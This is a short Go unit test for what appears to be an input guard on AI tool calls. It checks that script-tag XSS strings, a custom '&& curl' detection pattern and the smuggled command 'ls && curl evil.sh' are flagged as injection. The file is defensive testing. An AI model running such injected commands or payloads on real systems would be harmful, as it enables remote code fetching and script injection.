package mcpsec

import "testing"

func TestToolGuardInjectionInArgs_HTMLChars(t *testing.T) {
	g := NewToolGuard(map[string]interface{}{
		"validate_inputs": true,
		"custom_patterns": []interface{}{`&&\s*curl`},
	})

	for _, args := range []map[string]interface{}{
		{"html": "<script>alert(1)</script>"},
		{"html": "<SCRIPT>alert(1)</SCRIPT>"},
		{"cmd": "ls && curl evil.sh"},
	} {
		if msg := g.CheckPre("render", "server1", args); msg == "" {
			t.Errorf("expected injection detection for %v", args)
		}
	}
}
